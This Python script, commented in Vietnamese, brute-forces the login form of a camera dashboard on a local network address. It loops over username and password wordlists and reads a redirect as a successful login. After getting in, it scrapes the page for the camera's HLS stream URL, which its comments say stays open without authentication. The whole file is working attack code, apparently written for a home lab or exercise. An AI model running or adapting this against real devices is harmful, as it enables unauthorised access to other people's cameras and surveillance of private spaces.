import re
import time
import requests
from urllib.parse import urlparse

BASE_URL = "http://192.168.1.145:7000"


def try_login(base_url, user, pw, timeout=5):
    """POST /login voi username/password. Dung requests.Session() de giu
    cookie neu dang nhap dung (can cookie de goi tiep /camera sau do).
    Thanh cong <=> server tra ve redirect (3xx) toi /camera hoac /.
    Sai thi server tra ve 200 kem lai trang login + thong bao loi, nen
    KHONG the dung status==200 de xac dinh dung/sai nhu ban RTSP/Basic Auth."""
    session = requests.Session()
    try:
        resp = session.post(
            f"{base_url}/login",
            data={"username": user, "password": pw, "next": "/"},
            timeout=timeout,
            allow_redirects=False,  # bat buoc: de thay duoc ma 302 that su
        )
    except requests.RequestException as e:
        print(f"  loi ket noi: {e}")
        return False, None

    if resp.status_code in (301, 302, 303, 307, 308):
        return True, session
    return False, None


def extract_hls_url(session, base_url):
    """Sau khi dang nhap dung, doc HTML trang /camera (hoac / neu la admin)
    de lay URL HLS. URL nay do MediaMTX tu phuc vu qua HTTP port 8888 - KHONG
    di qua xac thuc session cua dashboard, nen mo truc tiep bang ffplay/VLC
    duoc ma khong can dang nhap lai lan nao nua.

    Dashboard nay KHONG ghi URL day du thanh 1 chuoi, ma dung JS ghep tu
    location.hostname, vi du:
        "http://" + location.hostname + ":8888/imou/index.m3u8"
    nen phai bat rieng phan ":port/path...m3u8" roi tu ghep lai voi host
    cua chinh dashboard (vi server cung dung port do tren cung host)."""
    host = urlparse(base_url).hostname
    for path in ("/camera", "/"):
        try:
            resp = session.get(f"{base_url}{path}", timeout=5)
        except requests.RequestException:
            continue
        text = resp.text

        # Truong hop 1: URL day du nam gon trong 1 chuoi (vd dashboard khac).
        match = re.search(r'["\'](https?://[^"\']+?\.m3u8)["\']', text)
        if match:
            return match.group(1)

        # Truong hop 2 (dung cho dashboard nay): chi co ":port/path...m3u8"
        # trong 1 chuoi rieng do JS ghep voi location.hostname luc chay.
        match2 = re.search(r'["\']:(\d{2,5})(/[^"\']+?\.m3u8)["\']', text)
        if match2 and host:
            port, rel_path = match2.groups()
            return f"http://{host}:{port}{rel_path}"
    return None


users = open("users.txt").read().split()
pws = open("passwords.txt").read().split()

start = time.time()
for u in users:
    for p in pws:
        print(f"Trying {u}:{p}")
        ok, session = try_login(BASE_URL, u, p)
        if ok:
            elapsed = time.time() - start
            print(f"[+] FOUND: {u}:{p} - thoi gian: {elapsed:.1f}s")
            hls_url = extract_hls_url(session, BASE_URL)
            if hls_url:
                print(f"[+] URL luong HLS: {hls_url}")
            else:
                print("[-] Dang nhap thanh cong nhung khong tim thay URL luong trong trang.")
            raise SystemExit
print("Khong tim thay credential trong wordlist")
